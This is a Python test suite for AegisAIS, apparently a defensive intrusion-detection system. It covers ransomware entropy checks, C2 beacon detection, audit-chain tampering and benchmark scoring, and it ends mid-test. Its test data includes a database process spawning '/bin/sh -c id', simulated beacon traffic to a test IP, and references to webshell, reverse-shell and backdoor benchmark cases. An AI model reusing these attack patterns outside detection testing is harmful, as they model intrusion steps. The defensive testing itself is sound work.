"""Comprehensive unit and integration tests for AegisAIS v4.0."""

from __future__ import annotations

import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.request
import zlib
from unittest import mock
from pathlib import Path

from aegis_immune.bench.harness import run_benchmark
from aegis_immune.circadian import CircadianBeaconSentinel
from aegis_immune.config import (
    ROLE_PRUNABLE,
    ImmuneConfig,
    PolicyIntegrityError,
    Posture,
)
from aegis_immune.crypto import MasterKeyStore, seal_bytes, sign_bytes, unseal_bytes
from aegis_immune.dashboard import create_dashboard_server
from aegis_immune.engine import AegisImmuneSystem
from aegis_immune.healing import ImmuneHealer
from aegis_immune.histology import analyze_file_histology
from aegis_immune.innate import ProcessWatchdog, _ps_records, read_process_identity
from aegis_immune.killchain import KillChainAutomaton
from aegis_immune.memory import ImmuneMemory
from aegis_immune.merkle import build_merkle_snapshot, diff_merkle_snapshots
from aegis_immune.simulator import run_immune_drills
from aegis_immune.topology import CausalTopologyGuard, ProcessNode


class TestAegisImmuneV4(unittest.TestCase):
    def test_all_sixteen_adversarial_drills_pass(self) -> None:
        results = run_immune_drills()
        self.assertEqual(len(results), 16)
        for drill in results:
            self.assertTrue(drill.passed, f"Drill failed: {drill.name} -> {drill.summary}")

    def test_micro_histology_catches_partial_encryption_and_ignores_clean_text(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_hist_") as tmp:
            p = Path(tmp) / "doc.txt"
            clean = ("Normal structured business log entry line=12345 status=OK\n" * 250).encode("utf-8")
            p.write_bytes(clean)
            clean_rep = analyze_file_histology(p, baseline_entropy=4.3)
            self.assertFalse(clean_rep.is_partial_encryption)

            # Corrupt only 15% with random ciphertext
            p.write_bytes(os.urandom(2048) + clean[2048:])
            attack_rep = analyze_file_histology(p, baseline_entropy=4.3)
            self.assertTrue(attack_rep.is_partial_encryption)
            self.assertLess(attack_rep.global_entropy, 7.4)  # Proves global Shannon alone would miss it!

    def test_circadian_sentinel_separates_periodic_c2_from_organic_traffic(self) -> None:
        sentinel = CircadianBeaconSentinel()
        for t in [100.0, 130.5, 159.8, 190.2, 220.4, 249.7, 280.1]:
            sentinel.record_contact("203.0.113.9:8443", t)
        for t in [100.0, 100.4, 101.0, 155.0, 156.2, 412.0, 413.0]:
            sentinel.record_contact("cdn.example.com:443", t)

        c2 = sentinel.analyze_endpoint("203.0.113.9:8443")
        org = sentinel.analyze_endpoint("cdn.example.com:443")
        self.assertTrue(c2.is_beacon)
        self.assertFalse(org.is_beacon)

    def test_killchain_automaton_escalates_on_three_stages(self) -> None:
        kc = KillChainAutomaton(window_sec=300.0, escalation_stage_count=3)
        kc.record("honeymesh_tampered", 100.0)
        kc.record("rogue_executable_dropped", 110.0)
        self.assertFalse(kc.evaluate(115.0).escalated)
        kc.record("permission_escalation", 120.0)
        alert = kc.evaluate(125.0)
        self.assertTrue(alert.escalated)
        self.assertEqual(alert.active_stages, ["RECON", "DELIVERY", "PERSISTENCE"])

    def test_merkle_and_topology_and_dashboard_v4(self) -> None:
        s1 = build_merkle_snapshot({"/a": "111", "/b": "222"})
        s2 = build_merkle_snapshot({"/a": "111", "/b": "999"})
        same, mod, _, _ = diff_merkle_snapshots(s1, s2)
        self.assertFalse(same)
        self.assertEqual(mod, ["/b"])

        guard = CausalTopologyGuard()
        graph = {
            10: ProcessNode(pid=10, ppid=1, comm="postgres", cmd="postgres", exe="/usr/bin/postgres"),
            11: ProcessNode(pid=11, ppid=10, comm="sh", cmd="/bin/sh -c id", exe="/bin/sh"),
        }
        self.assertEqual(len(guard.analyze_graph(graph)), 1)

        with tempfile.TemporaryDirectory(prefix="aegis_v4_dash_") as tmp:
            root = Path(tmp)
            app = root / "app"
            app.mkdir()
            (app / "ok.txt").write_text("hello", encoding="utf-8")
            ais = AegisImmuneSystem(
                ImmuneConfig(watch_paths=[str(app)], state_dir=str(root / "state"), key_backend="file")
            )
            ais.train(sample_rounds=1, sample_delay_sec=0.0)
            srv = create_dashboard_server(ais, host="127.0.0.1", port=0)
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                with urllib.request.urlopen(f"http://127.0.0.1:{port}/api/status", timeout=3) as r:
                    st = json.loads(r.read().decode("utf-8"))
                    self.assertEqual(st["version"], "4.0.0")
                    # The dashboard reads the same list, so it can name tolerated files.
                    self.assertEqual(st["tolerated_paths"], [])
                    self.assertTrue(st["tolerated_known"])
            finally:
                srv.shutdown()
                srv.server_close()
                ais.close()

    def test_benchmark_attribution_requires_touched_path_or_own_pid(self) -> None:
        from aegis_immune.bench.harness import _attributable
        from aegis_immune.innate import InnateSignal

        def signal(target: str, layer: str = "process_watchdog") -> InnateSignal:
            return InnateSignal(
                layer=layer,
                kind="test",
                severity="HIGH",
                target=target,
                detail="",
                signature="sig",
                danger_score=0.9,
            )

        with tempfile.TemporaryDirectory(prefix="aegis_attr_") as tmp:
            root = Path(tmp)
            touched = root / "app" / "main.py"
            touched.parent.mkdir()
            touched.write_text("x", encoding="utf-8")

            # Path signals must point at a touched path, not merely the watched root.
            self.assertTrue(_attributable(signal(str(touched), "file_integrity"), [touched], root, set()))
            self.assertFalse(
                _attributable(signal(str(root / "other.py"), "file_integrity"), [touched], root, set())
            )

            # Pid signals count only for a process this case actually spawned.
            spawned = signal("pid:4242")
            self.assertTrue(_attributable(spawned, [], root, {4242}))
            self.assertFalse(_attributable(spawned, [], root, {4243}))
            self.assertFalse(_attributable(spawned, [], root, set()))

    def test_benchmark_setup_failure_is_reported_without_masking_it(self) -> None:
        from aegis_immune.bench.corpus import ALL_CASES
        from aegis_immune.bench.harness import run_case

        with mock.patch(
            "aegis_immune.bench.harness.write_baseline",
            side_effect=OSError("simulated baseline failure"),
        ):
            result = run_case(ALL_CASES[0], detectors=16)

        self.assertEqual(result.error, "OSError: simulated baseline failure")

    def test_benchmark_errors_are_scored_conservatively(self) -> None:
        from types import SimpleNamespace

        import aegis_immune.bench.harness as harness
        from aegis_immune.bench.harness import CaseResult

        cases = [
            SimpleNamespace(case_id=case_id, policy_dependent=False)
            for case_id in ("mal_detected", "mal_failed", "ben_clean", "ben_failed")
        ]

        def result(
            case_id: str, label: str, *, hard_hits: int = 0, error: str = "", evasion: bool = False
        ) -> CaseResult:
            return CaseResult(
                case_id=case_id,
                label=label,
                family="test_family",
                layer="file_integrity",
                benign_class="clean" if label == "benign" else "",
                rationale="test case",
                expects="test signal",
                hard_hits=hard_hits,
                soft_hits=0,
                kinds=[],
                train_ms=0.0,
                scan_ms=0.0,
                threat_level="n/a",
                error=error,
                evasion=evasion,
            )

        results = [
            result("mal_detected", "malicious", hard_hits=1),
            result("mal_failed", "malicious", error="RuntimeError: failed", evasion=True),
            result("ben_clean", "benign"),
            result("ben_failed", "benign", error="RuntimeError: failed"),
        ]
        with mock.patch.object(harness, "ALL_CASES", cases), mock.patch.object(
            harness, "run_case", side_effect=results
        ):
            report = harness.run_benchmark()

        self.assertEqual(
            (report.metrics["tp"], report.metrics["fp"], report.metrics["tn"], report.metrics["fn"]),
            (1, 1, 1, 1),
        )
        self.assertEqual(report.metrics["errors"], 2)
        self.assertEqual(report.metrics["evasion_rate"], 1.0)
        self.assertEqual(report.false_positives, ["ben_failed"])
        self.assertEqual(report.false_negatives, ["mal_failed"])
        self.assertEqual(report.benign_breakdown["clean"]["errors"], 1)
        self.assertEqual(report.layers["file_integrity"]["fp"], 1)
        self.assertEqual(report.layers["file_integrity"]["fn"], 1)

    def test_benchmark_harness_scores_cases_end_to_end(self) -> None:
        from aegis_immune.bench import run_benchmark

        report = run_benchmark(
            only=[
                "mal_php_webshell",
                "mal_prune_outside_window",
                "mal_proc_reverse_shell",
                "ben_prune_in_declared_window",
                "ben_noop_rescan",
                "ben_proc_backup",
            ],
            detectors=64,
        )
        by_id = {r.case_id: r for r in report.results}
        self.assertEqual(len(by_id), 6)
        self.assertGreater(by_id["mal_php_webshell"].hard_hits, 0)
        self.assertEqual(by_id["ben_noop_rescan"].hard_hits, 0)

        # A pid-targeted signal only counts when the case spawned that process.
        self.assertGreater(by_id["mal_proc_reverse_shell"].hard_hits, 0)
        self.assertEqual(by_id["ben_proc_backup"].hard_hits, 0)
        self.assertEqual(report.layers["process_watchdog"]["tp"], 1)
        self.assertEqual(report.layers["process_watchdog"]["fp"], 0)
        self.assertEqual(report.layers["file_integrity"]["tp"], 2)
        self.assertEqual(report.layers["file_integrity"]["fp"], 0)

        self.assertEqual(report.metadata["corpus_version"], "2026-11-24.7")
        self.assertEqual(report.metrics["tp"], 3)
        self.assertGreaterEqual(report.metrics["tn"], 3)
        self.assertEqual(
            report.metrics["tp"] + report.metrics["fp"] + report.metrics["tn"] + report.metrics["fn"],
            6,
        )
        self.assertEqual(report.metrics["false_positive_rate"], 0.0)
        self.assertGreater(by_id["mal_prune_outside_window"].hard_hits, 0)

        # Deletion acceptance is measured, not assumed: without the declared window the
        # benign prune is a false positive, so the policy buys back that FPR.
        cost = {row["case_id"]: row for row in report.policy_cost}
        prune = cost["ben_prune_in_declared_window"]
        self.assertEqual(prune["declared_hits"], 0)
        self.assertGreater(prune["policy_removed_hits"], 0)
        self.assertGreater(report.metrics["fpr_without_policy"], 0.0)
        # Every malicious case in this subset is detected either way, so the counterfactual
        # recall is exactly 1.0. An upper bound matters: counting a benign counterfactual as a
        # recovered detection pushes this above 1.0, which is how the number went wrong once.
        self.assertEqual(report.metrics["recall_without_policy"], 1.0)

    def test_volatile_backdoor_premise_still_measures_the_policy_cost(self) -> None:
        """Lock the premise of `mal_volatile_backdoor`.

        The README's full-corpus recall depends on this payload being invisible to every
        content rule and inert under the declared roles. If a new TLR rule matches it, or the
        policy stops declaring `web/*` volatile, the quoted number silently stops meaning
        what it says — so the premise is asserted, not assumed.
        """
        from aegis_immune.bench.corpus import ALL_CASES, EventContext, write_baseline
        from aegis_immune.bench.harness import run_case
        from aegis_immune.innate import TollLikeReceptorScanner

        case = next(c for c in ALL_CASES if c.case_id == "mal_volatile_backdoor")
        self.assertTrue(case.policy_dependent, "the benchmark only prices marked cases")

        with tempfile.TemporaryDirectory(prefix="aegis_volatile_") as tmp:
            root = Path(tmp).resolve() / "tree"
            write_baseline(root)
            touched = case.event(EventContext(root=root, canaries=(), spawn=lambda argv: None))
            payload = next(p for p in touched if p.name == "catalog.php")
            self.assertEqual(payload.stat().st_mode & 0o111, 0, "payload must not be executable")
            # The counterfactual catches it only because the suffix marks it runnable.
            self.assertEqual(payload.suffix, ".php")
            self.assertEqual(
                TollLikeReceptorScanner().scan_file(payload),
                [],
                "a TLR rule now matches the payload: the policy-cost case no longer isolates policy",
            )

        declared = run_case(case, detectors=64)
        self.assertEqual(declared.error, "")
        self.assertEqual(
            (declared.hard_hits, declared.soft_hits),
            (0, 0),
            "under the declared roles the payload must be entirely silent",
        )
        without_roles = run_case(case, detectors=64, ignore_policy=True)
        self.assertGreater(without_roles.hard_hits, 0, "removing the roles must expose the payload")
        self.assertIn("file_integrity/rogue_executable_dropped", without_roles.kinds)

    def test_full_corpus_matches_published_readme_metrics(self) -> None:
        """Every published detection number must equal a fresh full-corpus run.

        The README is the source of truth here: the values are parsed back out of it rather
        than duplicated below, so changing the corpus, a detector or the policy fails this
        test until the published figures (and this comparison) are updated together.
        Latency is deliberately excluded; it varies run to run and the README says so.
        """
        report = run_benchmark()
        metrics = report.metrics
        readme = (Path(__file__).resolve().parent.parent / "README.md").read_text(
            encoding="utf-8"
        )

        header = re.search(
            r"(\d+) malicious / (\d+) benign cases\b.*?\b(\d+) V-detectors\b.*?posture `(\w+)`",
            readme,
            re.DOTALL,
        )
        self.assertIsNotNone(header, "the measured-performance header moved or changed shape")
        assert header is not None
        self.assertEqual(
            (
                int(header.group(1)),
                int(header.group(2)),
                int(header.group(3)),
                header.group(4),
            ),
            (
                metrics["malicious_cases"],
                metrics["benign_cases"],
                report.metadata["v_detectors"],
                report.metadata["posture"],
            ),
        )

        published_rows = {}
        for line in readme.splitlines():
            cells = [cell.strip() for cell in line.strip().strip("|").split("|")]
            if len(cells) != 6:
                continue
            name = cells[0].strip("*")
            if name not in {
                "File integrity",
                "Process watchdog",
                "Causal topology",
                "All scored layers",
            }:
                continue
            published_rows[name] = (
                [int(value) for value in cells[1].split(" / ")],
                [int(value) for value in cells[2].split(" / ")],
                [float(value.strip("*")) for value in cells[3:]],
            )
        self.assertEqual(
            set(published_rows),
            {"File integrity", "Process watchdog", "Causal topology", "All scored layers"},
        )

        layer_keys = {
            "File integrity": "file_integrity",
            "Process watchdog": "process_watchdog",
            "Causal topology": "causal_topology",
        }
        for name, (cases, outcomes, scores) in published_rows.items():
            if name == "All scored layers":
                actual = metrics
                malicious, benign = metrics["malicious_cases"], metrics["benign_cases"]
                tp, fp, tn, fn = metrics["tp"], metrics["fp"], metrics["tn"], metrics["fn"]
                precision, recall = metrics["precision"], metrics["recall"]
                fpr = metrics["false_positive_rate"]
            else:
                actual = report.layers[layer_keys[name]]
                malicious, benign = actual["malicious_cases"], actual["benign_cases"]
                tp, fp, tn, fn = actual["tp"], actual["fp"], actual["tn"], actual["fn"]
                precision, recall = actual["precision"], actual["recall"]
                fpr = actual["false_positive_rate"]
            self.assertEqual(cases, [malicious, benign], name)
            self.assertEqual(outcomes, [tp, fp, tn, fn], name)
            self.assertEqual(
                [f"{value:.3f}" for value in scores],
                [f"{precision:.3f}", f"{recall:.3f}", f"{fpr:.3f}"],
                name,
            )

        f1 = re.search(r"\| F1, all scored layers \| \*\*([\d.]+)\*\* \|", readme)
        self.assertIsNotNone(f1, "the F1 row moved or changed shape")
        assert f1 is not None
        self.assertEqual(f1.group(1), f"{metrics['f1']:.3f}")

        evasion = re.search(
            r"Evasion rate \((\d+) string-rule evasions\) \| \*\*([\d.]+)\*\* "
            r"\((\d+)/(\d+) undetected\)",
            readme,
        )
        self.assertIsNotNone(evasion, "the evasion row moved or changed shape")
        assert evasion is not None
        self.assertEqual(
            (
                int(evasion.group(1)),
                evasion.group(2),
                int(evasion.group(3)),
                int(evasion.group(4)),
            ),
            (
                metrics["evasion_cases"],
                f"{metrics['evasion_rate']:.3f}",
                metrics["evaded_cases"],
                metrics["evasion_cases"],
            ),
        )

        class_fprs = re.findall(
            r"False-positive rate, (non-mutating|legitimately mutating) benign "
            r"\(`n=(\d+)`\) \| \*\*([\d.]+)\*\*",
            readme,
        )
        self.assertEqual(len(class_fprs), 2, "the benign FPR rows moved or changed shape")
        for label, published_count, published_fpr in class_fprs:
            mutating = label == "legitimately mutating"
            rows = [
                r
                for r in report.results
                if r.label == "benign" and (r.benign_class == "mutating") == mutating
            ]
            self.assertEqual(int(published_count), len(rows), label)
            actual_fpr = sum(1 for r in rows if r.hard_hits > 0) / len(rows)
            self.assertEqual(published_fpr, f"{actual_fpr:.3f}", label)

        recall_row = re.search(
            r"\| Recall \| \*\*([\d.]+)\*\* \((\d+)/(\d+)\) \| "
            r"\*\*([\d.]+)\*\* \((\d+)/(\d+)\) \|",
            readme,
        )
        self.assertIsNotNone(recall_row, "the policy-cost recall row moved or changed shape")
        assert recall_row is not None
        recovered = sum(
            1
            for c in report.policy_cost
            if c["label"] == "malicious"
            and not c["declared_hits"]
            and c["policy_removed_hits"]
        )
        self.assertEqual(recall_row.group(1), f"{metrics['recall']:.3f}")
        self.assertEqual(int(recall_row.group(2)), metrics["tp"])
        self.assertEqual(int(recall_row.group(3)), metrics["tp"] + metrics["fn"])
        self.assertEqual(recall_row.group(4), f"{metrics['recall_without_policy']:.3f}")
        self.assertEqual(int(recall_row.group(5)), metrics["tp"] + recovered)
        self.assertEqual(int(recall_row.group(6)), metrics["tp"] + metrics["fn"])

        fpr_row = re.search(
            r"\| False-positive rate \| \*\*([\d.]+)\*\* \((\d+)/(\d+)\) \| "
            r"\*\*([\d.]+)\*\* \((\d+)/(\d+)\) \|",
            readme,
        )
        self.assertIsNotNone(fpr_row, "the policy-cost FPR row moved or changed shape")
        assert fpr_row is not None
        introduced = sum(
            1
            for c in report.policy_cost
            if c["label"] == "benign"
            and not c["declared_hits"]
            and c["policy_removed_hits"]
        )
        self.assertEqual(fpr_row.group(1), f"{metrics['false_positive_rate']:.3f}")
        self.assertEqual(int(fpr_row.group(2)), metrics["fp"])
        self.assertEqual(int(fpr_row.group(3)), metrics["fp"] + metrics["tn"])
        self.assertEqual(fpr_row.group(4), f"{metrics['fpr_without_policy']:.3f}")
        self.assertEqual(int(fpr_row.group(5)), metrics["fp"] + introduced)
        self.assertEqual(int(fpr_row.group(6)), metrics["fp"] + metrics["tn"])

        trade = re.search(
            r"gives up \*\*(\d+) of (\d+) malicious cases\*\* \(([\d.]+) recall\)",
            readme,
        )
        self.assertIsNotNone(trade, "the policy-cost trade sentence moved or changed shape")
        assert trade is not None
        self.assertEqual(int(trade.group(1)), recovered)
        self.assertEqual(int(trade.group(2)), metrics["malicious_cases"])
        self.assertEqual(
            trade.group(3),
            f"{metrics['recall_without_policy'] - metrics['recall']:.3f}",
        )

        buys = re.search(
            r"buys back\s+\*\*(\d+) of (\d+) benign cases\*\*' worth of false positives "
            r"\(([\d.]+) FPR\)",
            readme,
        )
        self.assertIsNotNone(buys, "the policy-cost purchase sentence moved or changed shape")
        assert buys is not None
        self.assertEqual(int(buys.group(1)), introduced)
        self.assertEqual(int(buys.group(2)), metrics["benign_cases"])
        self.assertEqual(buys.group(3), f"{metrics['fpr_without_policy']:.3f}")

    def test_scan_reads_the_process_table_once(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_proc_once_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            (root / "main.py").write_text("print('ok')\n", encoding="utf-8")
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                calls = []
                original = ProcessWatchdog.list_processes

                def counting(self):
                    calls.append(1)
                    return original(self)

                with mock.patch.object(ProcessWatchdog, "list_processes", counting):
                    ais.scan_once()
                self.assertEqual(
                    len(calls), 1, "watchdog and topology must share one process snapshot"
                )
            finally:
                ais.close()

    def test_treg_tolerance_survives_two_edits_of_same_file(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_treg_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            target = root / "config.yaml"
            target.write_text("mode: base\n", encoding="utf-8")
            ais = AegisImmuneSystem(
                ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(Path(tmp) / "state"),
                    posture=Posture.MONITOR,
                    key_backend="file",
                )
            )
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                resolved = str(target.resolve())

                target.write_text("mode: edited-once\n", encoding="utf-8")
                first = ais.scan_once()
                first_sigs = [
                    s.signature for s in first.innate_signals if s.layer == "file_integrity"
                ]
                self.assertEqual(first_sigs, [f"file_integrity:file_modified:{resolved}"])

                ais.memory.add_tolerance(
                    first_sigs[0],
                    reason="config is rewritten by the service",
                    ttl_sec=3600,
                )

                # Second edit has a different content digest; the tolerance must still match.
                target.write_text("mode: edited-twice\n", encoding="utf-8")
                second = ais.scan_once()
                self.assertEqual(
                    [s for s in second.innate_signals if s.layer == "file_integrity"],
                    [],
                )
                self.assertFalse(second.merkle_intact, "drift is suppressed, not hidden")
                entry = ais.memory.list_tolerances()[0]
                self.assertEqual(entry["suppressed_count"], 1)
                self.assertIsNotNone(entry["last_suppressed_at"])

                # The tolerance is keyed to this kind: encryption on the same path still alerts.
                target.write_bytes(os.urandom(4096))
                third = ais.scan_once()
                self.assertIn(
                    "file_encrypted_tamper", {s.kind for s in third.innate_signals}
                )
            finally:
                ais.close()

    def test_treg_tolerance_ttl_path_scope_and_counter(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_treg_unit_") as tmp:
            mem = ImmuneMemory(Path(tmp) / "memory.db", Path(tmp) / "master.key")
            try:
                sig = "file_integrity:file_modified:/srv/app/config.yaml"
                mem.add_tolerance(sig, ttl_sec=60)

                self.assertTrue(mem.is_tolerated(sig, "/srv/app/config.yaml"))
                self.assertFalse(
                    mem.is_tolerated("file_integrity:file_modified:/etc/passwd", "/etc/passwd")
                )
                entry = mem.list_tolerances()[0]
                self.assertEqual(entry["suppressed_count"], 1)
                self.assertFalse(entry["expired"])

                expiry = float(entry["expires_at"])
                self.assertFalse(mem.is_tolerated(sig, "/srv/app/config.yaml", now=expiry))
                self.assertTrue(mem.list_tolerances(now=expiry)[0]["expired"])
                self.assertEqual(mem.active_tolerance_count(now=expiry), 0)

                mem.add_tolerance("*", path_scope="/srv/app/logs")
                self.assertTrue(
                    mem.is_tolerated(
                        "file_integrity:file_modified:/srv/app/logs/a.log",
                        "/srv/app/logs/a.log",
                    )
                )
                self.assertTrue(
                    mem.is_tolerated(
                        "micro_histology:partial_ransomware_histology:/srv/app/logs/b.log",
                        "/srv/app/logs/b.log",
                    )
                )
                self.assertFalse(
                    mem.is_tolerated(
                        "file_integrity:file_modified:/srv/app/other.log",
                        "/srv/app/other.log",
                    )
                )
                self.assertEqual(mem.suppressed_total(), 3)
            finally:
                mem.close()

    def test_concurrent_audit_writes_stay_transactional(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_audit_") as tmp:
            db_path = Path(tmp) / "memory.db"
            key_path = Path(tmp) / "master.key"
            ImmuneMemory(db_path, key_path).close()  # create schema and key once

            writers, per_writer = 4, 15
            errors = []

            def write_events(idx: int) -> None:
                try:
                    mem = ImmuneMemory(db_path, key_path)
                    try:
                        for i in range(per_writer):
                            mem.log_event("concurrent_write", "INFO", {"writer": idx, "i": i})
                    finally:
                        mem.close()
                except Exception as exc:  # noqa: BLE001 - surfaced through ``errors``
                    errors.append(exc)

            threads = [threading.Thread(target=write_events, args=(i,)) for i in range(writers)]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join(timeout=60)

            self.assertEqual(errors, [])
            self.assertTrue(all(not t.is_alive() for t in threads), "writer thread hung on the lock")

            mem = ImmuneMemory(db_path, key_path)
            try:
                valid, count, err = mem.verify_audit_chain()
                self.assertTrue(valid, f"audit chain forked under concurrent writers: {err}")
                self.assertEqual(count, writers * per_writer)
            finally:
                mem.close()

    def test_audit_tail_truncation_and_anchor_tampering_are_detected(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_anchor_") as tmp:
            db_path = Path(tmp) / "state" / "immune_memory.db"
            key_path = Path(tmp) / "state" / "master.key"
            mem = ImmuneMemory(db_path, key_path)
            try:
                for i in range(5):
                    mem.log_event("probe", "LOW", {"i": i})
                valid, count, err = mem.verify_audit_chain()
                self.assertTrue(valid, err)
                self.assertEqual(count, 5)

                # Deleting the newest rows leaves a chain that still verifies from GENESIS;
                # only the out-of-database anchor can notice.
                mem._conn.execute("DELETE FROM audit_chain WHERE seq > 3")
                mem._conn.commit()
                valid, count, err = mem.verify_audit_chain()
                self.assertFalse(valid, "tail truncation must be detected")
                self.assertIn("truncated", err or "")

                # Appending after the truncation requires the key, so the anchor advances
                # with the new head and the chain verifies again.
                mem.log_event("probe", "LOW", {"i": "after"})
                valid, _, err = mem.verify_audit_chain()
                self.assertTrue(valid, err)
            finally:
                mem.close()

            anchor = db_path.parent / "audit_head.json"

            # A removed anchor fails closed: it is never silently rebuilt.
            anchor.unlink()
            mem = ImmuneMemory(db_path, key_path)
            try:
                valid, _, err = mem.verify_audit_chain()
                self.assertFalse(valid)
                self.assertIn("missing", err or "")
            finally:
                mem.close()

            adopted = ImmuneMemory(db_path, key_path, adopt_unanchored=True)
            try:
                valid, _, err = adopted.verify_audit_chain()
                self.assertTrue(valid, err)
            finally:
                adopted.close()

            # A rewritten anchor no longer matches its MAC.
            data = json.loads(anchor.read_text(encoding="utf-8"))
            data["seq"] = int(data["seq"]) + 5
            anchor.write_text(json.dumps(data), encoding="utf-8")
            mem = ImmuneMemory(db_path, key_path)
            try:
                valid, _, err = mem.verify_audit_chain()
                self.assertFalse(valid)
                self.assertIn("MAC", err or "")
            finally:
                mem.close()

    def test_incremental_attestation_reuses_hashes_and_still_detects_change(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_inc_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            target = root / "a.txt"
            target.write_text("one\n", encoding="utf-8")
            ais = AegisImmuneSystem(
                ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(Path(tmp) / "state"),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                )
            )
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)

                ais.scan_once()
                self.assertEqual(ais.fim.last_hashes_computed, 0)
                self.assertEqual(ais.fim.last_hashes_reused, 1)

                target.write_text("two\n", encoding="utf-8")
                changed = ais.scan_once()
                self.assertEqual(ais.fim.last_hashes_computed, 1)
                self.assertIn("file_modified", {s.kind for s in changed.innate_signals})

                ais.scan_once()
                self.assertEqual(ais.fim.last_hashes_computed, 0, "unchanged file must not be re-hashed")
                self.assertEqual(ais.fim.last_hashes_reused, 1)

                ais.config.full_sweep_interval_sec = 0.0
                ais.scan_once()
                self.assertTrue(ais.fim.last_full_sweep, "sweep must re-hash even when stat is unchanged")
                self.assertEqual(ais.fim.last_hashes_computed, 1)
            finally:
                ais.close()

    def test_neutralize_process_refuses_recycled_pid(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_pid_") as tmp:
            cfg = ImmuneConfig(state_dir=str(Path(tmp) / "state"), posture=Posture.CONTAIN)
            cfg.ensure_dirs()
            healer = ImmuneHealer(cfg, b"\x00" * 32)

            proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
            try:
                identity = read_process_identity(proc.pid)
                self.assertIsNotNone(identity, "could not read process identity on this platform")
                assert identity is not None
                self.assertTrue(identity.start_time)

                # Same PID, different start time: the classic recycled-PID containment bug.
                recycled = healer.neutralize_process(
                    proc.pid,
                    "stale detection snapshot",
                    expected_start=identity.start_time + "+recycled",
                )
                self.assertFalse(recycled.success)
                self.assertEqual(recycled.action, "refused_pid_reuse")
                self.assertIsNone(proc.poll(), "a recycled PID must never be signalled")

                # No recorded start time: identity cannot be proven, so containment refuses.
                unverifiable = healer.neutralize_process(proc.pid, "no recorded identity")
                self.assertFalse(unverifiable.success)
                self.assertEqual(unverifiable.action, "refused_no_identity")
                self.assertIsNone(proc.poll(), "an unverifiable PID must never be signalled")

                # The verified identity is still contained normally.
                confirmed = healer.neutralize_process(
                    proc.pid,
                    "verified identity",
                    expected_start=identity.start_time,
                )
                self.assertTrue(confirmed.success, confirmed.detail)
                self.assertEqual(confirmed.action, "suspended_pid")
            finally:
                proc.kill()
                proc.wait(timeout=10)

    def test_status_reports_recent_tolerated_drift_after_restart(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_drift_status_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            (root / "src" / "main.py").write_text("v1\n", encoding="utf-8")
            base = root.resolve()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={str(base / "src" / "*.py"): "volatile"},
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                (root / "src" / "main.py").write_text("v2\n", encoding="utf-8")
                ais.scan_once()
            finally:
                ais.close()

            restarted = AegisImmuneSystem(cfg)
            try:
                recent = restarted.status()["tolerated_drift_recent"]
                self.assertTrue(recent, "the audit must outlive the process that wrote it")
                latest = recent[0]
                self.assertEqual(latest["reason"], "scan")
                self.assertEqual(latest["files"], 1)
                self.assertEqual(
                    [(Path(p["path"]).name, p["allowed_by"]) for p in latest["paths"]],
                    [("main.py", "volatile")],
                )
                self.assertEqual(latest["added"], [str(base / "src" / "main.py")])
                self.assertRegex(latest["at"], r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")
            finally:
                restarted.close()

    def test_authorized_change_roles_and_maintenance_window(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_auth_") as tmp:
            root = Path(tmp) / "app"
            for sub in ("src", "logs", "conf"):
                (root / sub).mkdir(parents=True)
            (root / "src" / "main.py").write_text("print('v1')\n", encoding="utf-8")
            (root / "src" / "util.py").write_text("VALUE = 1\n", encoding="utf-8")
            (root / "logs" / "app.log").write_text("line 1\n", encoding="utf-8")
            (root / "conf" / "service.yaml").write_text("port: 8080\n", encoding="utf-8")
            base = root.resolve()

            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={
                    str(base / "src" / "*.py"): "volatile",
                    str(base / "logs" / "*.log"): "append_only",
                },
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)

                # Declared-mutable source edit and an append to the log: authorized.
                (root / "src" / "main.py").write_text("print('v2')\n", encoding="utf-8")
                with open(root / "logs" / "app.log", "a", encoding="utf-8") as handle:
                    handle.write("line 2\n")
                # Immutable config rewrite: still tampering.
                (root / "conf" / "service.yaml").write_text("port: 9090\n", encoding="utf-8")

                report = ais.scan_once()
                hard = {Path(s.target).name for s in report.innate_signals if s.severity in ("HIGH", "CRITICAL")}
                self.assertEqual(hard, {"service.yaml"}, "only the immutable path may alert")

                # Authorized is not invisible: the source edit and the log append are
                # counted and surfaced, because silence alone would hide operator activity.
                self.assertEqual(report.tolerated_files, 2, report.tolerated_files)
